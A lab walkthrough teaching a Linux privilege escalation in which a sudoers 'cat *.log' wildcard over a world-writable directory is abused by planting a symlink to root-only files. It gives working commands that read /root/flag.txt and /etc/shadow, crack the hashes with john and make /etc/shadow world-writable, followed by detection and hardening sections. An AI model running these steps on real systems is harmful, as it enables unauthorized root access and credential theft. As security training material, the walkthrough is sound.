# C03 · Station D — sudoers wildcard + symlink · ★★★☆

> **Chapter:** [[Chapter-03-Overview]] · **Previous:** [[C03-Station-C-LD_PRELOAD-env_keep]] · **Next:** [[C03-Station-E-Eval-Injection]]
> **Host:** `hollow-dmz-01` · **Target binary:** `/usr/bin/cat` (plain, root-owned, not SUID) running under sudo
> **In one line:** sudo's `*.log` wildcard matches **a filename**, you can create any filename in `/var/log/app` (it's world-writable), and `cat` happily follows the symlink you plant — so sudo reads the flag for you.

> **Jargon kit — skim this once:**
> - **sudoers wildcard (`*`)** — the glob character inside a sudoers command spec. Sudo matches the user's command against the pattern using `fnmatch`, not the shell. `*` matches any run of characters **except `/`**, so `/var/log/app/*.log` matches `pwn.log` but not `../../etc/shadow`.
> - **`fnmatch`** — a C library function (`fnmatch(3)`) that does filename-pattern matching. Sudo uses it on the **as-written path string** — it never asks the kernel what inode the path actually points at.
> - **symbolic link (symlink)** — a tiny file whose contents are a path string. When another program opens it, the kernel transparently redirects the open to whatever path the symlink stores. Compare with a **hard link**, which is a second directory entry pointing at the *same inode* (same file, two names).
> - **directory write bit** — the `w` on a directory (`drwxrwxrwx`) grants the right to **add, remove, or rename entries in the directory**. It is **not** permission to edit files inside. You can create a symlink in `/var/log/app` even though you have no read permission on the file the symlink points at — the perms on the *target* are checked later, by whoever follows the link.
> - **`O_NOFOLLOW`** — a flag to `open(2)`. When set, the kernel refuses to open a symlink and returns `ELOOP` instead. Without it (the default), `open` quietly resolves symlinks. `cat` does not set it.

Cousin of [[C02-Station-C-Writable-Drop-Dir]] — the writable directory there was the planting ground for a cron'd script; here it's the planting ground for a sudo'd reader.

---

## 1. Mission brief

Ops wanted engineers to be able to `cat` log files under `/var/log/app` without full sudo. They wrote a wildcard rule for `*.log` and made the directory world-writable "so apps can drop logs there". You don't touch the rule. You don't touch the apps. You plant one symlink.

---

## 2. Recon

### 2.1 Read the rule, token by token

```bash
labuser1@target-sudo:~$ sudo -l
...
    (ALL) NOPASSWD: /usr/bin/cat /var/log/app/*.log
```

| Token | Meaning |
|---|---|
| `(ALL)` | Run as any target user (default: root). |
| `NOPASSWD:` | No password required. |
| `/usr/bin/cat` | The exact command binary. |
| `/var/log/app/*.log` | Argument pattern. `*` is a sudoers glob — it matches any run of characters **except `/`**. |

### 2.2 Check the directory the wildcard reaches into

```bash
labuser1@target-sudo:~$ ls -ld /var/log/app
drwxrwxrwx 1 root root 4096 ... /var/log/app
```

Nine `rwx` characters = mode `0777`. The owner is `root`, but the **directory write bit is set for "other"** — anyone can create, rename, or delete entries in it.

```bash
labuser1@target-sudo:~$ ls -la /var/log/app
total 0
drwxrwxrwx 1 root     root     4096 ... .
drwxr-xr-x 1 root     root     4096 ... ..
```

Empty. Writable directory + privileged reader + wildcard match = plant time.

---

## 3. The flaw (one sentence)

Sudo's wildcard matches **any filename ending in `.log`** inside `/var/log/app/`, you can create any filename in that directory (symlinks included), and `cat` follows symlinks by default — so a symlink named `pwn.log` pointing at `/root/flag.txt` turns the sudoers rule into *"read any file root can read"*.

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>You</b><br/>ln -s /root/flag.txt<br/>/var/log/app/pwn.log"] --> B["<b>You</b><br/>sudo /usr/bin/cat<br/>/var/log/app/pwn.log"]
    B --> C{"<b>sudo</b>: does the path<br/>match the rule's<br/>*.log glob?"}
    C -->|"fnmatch:<br/>pwn.log matches *.log → YES"| D["<b>sudo</b>: setuid(0)<br/>execve('/usr/bin/cat',<br/>argv=['cat','/var/log/app/pwn.log'])"]
    D --> E["<b>cat</b> (euid=0):<br/>open('/var/log/app/pwn.log',<br/>O_RDONLY)"]
    E --> F{"<b>kernel</b>: the inode<br/>is a symlink —<br/>resolve or refuse?"}
    F -->|"no O_NOFOLLOW<br/>→ follow to /root/flag.txt"| G["<b>kernel</b>: check read<br/>perm against euid=0 → OK<br/>return FD on flag.txt"]
    G --> H["<b>cat</b>: read(fd) → write(stdout)<br/>R2R{...} printed"]
    style A fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style C fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style F fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style H fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

> **Three components, three safe-looking decisions.** Sudo says yes because the *string* matches the pattern. The kernel follows the symlink because `cat` never said not to. Root's read permission on `/root/flag.txt` applies because the process is now root. Each decision is normal in isolation; together they're a read-anywhere.

### The surprise, side-by-side

```bash
# BEFORE — the flag is unreadable by you
labuser1@target-sudo:~$ ls -la /root/flag.txt
ls: cannot access '/root/flag.txt': Permission denied
labuser1@target-sudo:~$ cat /root/flag.txt
cat: /root/flag.txt: Permission denied


# AFTER — plant a symlink in the writable dir, sudo cat follows it
labuser1@target-sudo:~$ ln -s /root/flag.txt /var/log/app/pwn.log
labuser1@target-sudo:~$ ls -la /var/log/app/pwn.log
lrwxrwxrwx 1 labuser1 labuser1 15 ... /var/log/app/pwn.log -> /root/flag.txt
labuser1@target-sudo:~$ sudo /usr/bin/cat /var/log/app/pwn.log
R2R{sud0_rules_rules_everything_around_me}
```

The `lrwxrwxrwx` row says it all: the first character is `l` (symlink), ownership is `labuser1 labuser1` (you planted it), and the arrow points at `/root/flag.txt` (a file you still can't open directly).

**One-line mechanic:** sudo's `fnmatch` runs on the *string* you typed, the kernel resolves symlinks on the *inode* behind it, and the two never compare notes — so a name that matches the pattern can hide an inode the pattern was meant to forbid.

### Full commands

**1. Plant the symlink.**

```bash
ln -s /root/flag.txt /var/log/app/pwn.log
```

| Token | What it does |
|---|---|
| `ln` | Create a link. |
| `-s` | Make it a **symbolic** link. Symlinks can point at files you don't have read permission on — the check happens at *follow* time, not at creation time. |
| `/root/flag.txt` | Link **target** — the path string the symlink stores. You never read it yourself; your UID has no permission on it. |
| `/var/log/app/pwn.log` | Link **name** — where the symlink lives. Name ends in `.log`, so it matches the sudoers glob. |

Confirm:

```bash
ls -la /var/log/app/pwn.log
# lrwxrwxrwx 1 labuser1 labuser1 15 ... /var/log/app/pwn.log -> /root/flag.txt
```

The `rwxrwxrwx` on the symlink is cosmetic — symlinks always display as world-everything; the real permission check is against the *target*, not the link.

**2. Trigger the read.**

```bash
sudo /usr/bin/cat /var/log/app/pwn.log
# R2R{sud0_rules_rules_everything_around_me}
```

Sudo matched `pwn.log` against `*.log`, transitioned to root, and handed the path to `cat`. `cat` called `open(path, O_RDONLY)`; the kernel resolved the symlink to `/root/flag.txt`, checked root's read permission (which exists), and returned a file descriptor on the flag. `cat` read it and printed it.

---

## 5. Why it works (the mechanic)

**One-line mechanic:** sudo matches **the path string** against the rule's pattern; the kernel follows **the symlink** behind that string when `cat` opens it — two separate checks that don't cross-reference.

Four facts:

1. **Sudo's match uses `fnmatch` on the as-written path.** `*` matches any run of characters except `/`. The match does not resolve symlinks and does not stat the file. `fnmatch("*.log", "pwn.log")` → true, and sudo is satisfied.
2. **`/var/log/app` is mode `0777`.** The directory write bit for "other" lets you create any entry: regular file, directory, FIFO, **symlink**. This is permission over the directory's *entries list*, not over the files those entries point at.
3. **`cat` calls `open(path, O_RDONLY)` without `O_NOFOLLOW`.** The kernel transparently follows the symlink and returns an FD on the real target. `cat` never knows there was a symlink in the chain.
4. **The permission check runs against the process's effective UID.** sudo set it to 0 before `execve`, so the kernel grants root's read permission on `/root/flag.txt`.

Combined, you have a **read-anywhere primitive**: any file root can read, you can read via `sudo cat <writable-dir>/<name>.log`.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | `labuser1` | `ln -s /root/flag.txt /var/log/app/pwn.log` — symlink entry created, owned by labuser1. |
| 1 | `labuser1` | `sudo /usr/bin/cat /var/log/app/pwn.log` |
| 1 | sudo | `fnmatch("/var/log/app/*.log", "/var/log/app/pwn.log")` → true. Policy says yes. |
| 1 | sudo | `setuid(0); execve("/usr/bin/cat", ["cat", "/var/log/app/pwn.log"], envp)` |
| 1 | cat (root) | `open("/var/log/app/pwn.log", O_RDONLY)` |
| 1 | kernel | Inode is a symlink. No `O_NOFOLLOW`. Resolves to `/root/flag.txt`, checks read perm against euid=0, returns FD. |
| 1 | cat (root) | `read(fd, ...); write(1, ...)` → `R2R{...}` on stdout. |

---

## 6. Pitfalls

### 6a. The sudoers wildcard does **not** match `/`

A common first attempt is `sudo /usr/bin/cat /var/log/app/../../root/flag.txt`. The pattern is `/var/log/app/*.log`; sudo's `fnmatch` refuses the `..` because `*` cannot span a `/`. Sudo prints *"Sorry, user labuser1 is not allowed to execute …"* and people often misread that as the rule being tighter than it is. The symlink trick works precisely because the path you type — `/var/log/app/pwn.log` — has no `/` outside the allowed prefix. The inode behind it is irrelevant to sudo.

### 6b. The link name must end in `.log`

The pattern is `*.log`, not `*`. A link called `/var/log/app/pwn` fails the match:

```bash
ln -s /root/flag.txt /var/log/app/pwn.log   # matches *.log — works
ln -s /root/flag.txt /var/log/app/pwn       # does NOT match — "not allowed"
```

### 6c. The same trick works on any root-readable file

The flag is one target; `/etc/shadow`, `/root/.ssh/*`, `/etc/sudoers.d/*`, any `root:root` mode-`0600` file — all reachable. Chain to offline hash cracking for a path to persistent root even after the lab resets:

```bash
ln -sf /etc/shadow /var/log/app/shadow.log
sudo /usr/bin/cat /var/log/app/shadow.log > /tmp/shadow.txt
john --wordlist=/usr/share/wordlists/rockyou.txt /tmp/shadow.txt
```

### 6d. Mutating commands over the same pattern are **write-anywhere**

Swap `cat` for a tool that modifies the file, and the read-anywhere becomes a write-anywhere:

```bash
# Hypothetical worse rule:
# (ALL) NOPASSWD: /usr/bin/chmod 666 /var/log/app/*.log

ln -sf /etc/shadow /var/log/app/pwn.log
sudo /usr/bin/chmod 666 /var/log/app/pwn.log   # would make /etc/shadow world-writable
```

`chmod`, `chown`, `truncate`, `tee`, `mv`, `rm` — any mutating command behind a sudoers wildcard over a writable directory is the same shape of bug with worse blast radius.

### 6e. `cat` is not the only culprit

Anything that calls plain `open(..., O_RDONLY)` falls for the same trick: `less`, `more`, `head`, `tail`, `grep`, `strings`, `cp`, `awk -f`. The defence is `O_NOFOLLOW` (or `realpath`-then-compare), and almost no standard tool sets it. `cat` is just the shortest example.

---

## 7. Blue team: detect

**Find every sudoers wildcard that reaches into a writable directory:**

```bash
# 1. list sudoers command specs containing a '*'
grep -rE 'NOPASSWD?.*\*' /etc/sudoers /etc/sudoers.d/ 2>/dev/null

# 2. for each prefix before the '*', check if the directory is user-writable
for p in $(grep -rohE '/[^[:space:]]+/\*' /etc/sudoers /etc/sudoers.d/ 2>/dev/null \
            | sed 's|/\*$||' | sort -u); do
    [ -d "$p" ] && find "$p" -maxdepth 0 -perm -0002 \
        -printf '[WORLDWRITE-SUDO-GLOB] %M %u:%g %p\n'
done
```

Any `[WORLDWRITE-SUDO-GLOB]` line is a Station D in the wild.

**Runtime (auditd):** watch for non-root processes creating symlinks inside the wildcard directory:

```
-w /var/log/app -p wa -k sudo_wild_write
```

`-p wa` audits write and attribute-change ops. Review hits with `ausearch -k sudo_wild_write`; look for `nametype=CREATE` events whose `objtype` is `SYMLINK` by a non-root UID.

---

## 8. Blue team: fix

**Immediate:**

```bash
# Lock the directory down.
chown root:root /var/log/app
chmod 0755 /var/log/app

# Then drop (or tighten) the wildcard rule.
rm /etc/sudoers.d/rtr-d-wildcard
```

**Structural:**

- **Never put a sudoers wildcard over a user-writable directory.** If a wildcard is unavoidable, the directory it points into must be root-owned and mode `0755` (or stricter). Users can't create entries there, so the wildcard can't be weaponised.
- **Prefer structured log readers over `cat`.** `journalctl -u <unit>` for systemd logs; membership in the `adm` group (which usually has read on `/var/log`) for file-based logs. Neither requires sudo on a general-purpose reader.
- **If a wrapper is unavoidable, refuse symlinks.** Open the file with `openat(..., O_NOFOLLOW)` and refuse `ELOOP`; or call `realpath` on the input and compare it with the expected directory prefix before reading.
  ```c
  int fd = open(path, O_RDONLY | O_NOFOLLOW);
  if (fd < 0 && errno == ELOOP) { fprintf(stderr, "refusing symlink\n"); exit(1); }
  ```
- **CI rule:** no sudoers command spec may contain `*` unless the wildcard directory is `0755 root:root` or stricter. One grep, one test, one failing build if someone regresses this.

---

## 9. What you learned

- **Three safe-looking decisions compose into a dangerous primitive.** A sudoers wildcard, a world-writable directory, and a default-follow-symlinks reader are each reasonable on their own. Together they're a read-anywhere.
- **Sudo's match uses `fnmatch` on the path string.** It doesn't resolve symlinks, it doesn't stat the file, and `*` doesn't cross `/`. Both facts are attack surface: a filename that matches the pattern can hide an inode that doesn't.
- **The directory write bit governs the *entries list*, not the files inside.** You can create a symlink in a directory without read permission on the file the symlink points at. The target's permission is checked when the link is **followed**, by whoever is doing the following. See [[C02-Station-C-Writable-Drop-Dir]].
- **Symlink-via-sudo is a read-anywhere.** With a mutating sudo command over the same wildcard, it becomes a write-anywhere (`chmod`, `chown`, `truncate`, `tee`, `rm`, `mv`).
- **The audit is two one-liners.** The §7 commands find every sudoers glob + writable-dir pair on the box. Wire them into nightly compliance.

---

> Next: [[C03-Station-E-Eval-Injection]] — the sudoers rule allows arbitrary argv, and the sudo'd script passes argv straight to `eval`.
> Related: [[C02-Station-C-Writable-Drop-Dir]] · [[C02-Station-E-Tar-Wildcard-Injection]] · [[Blue-Team-Playbook]]
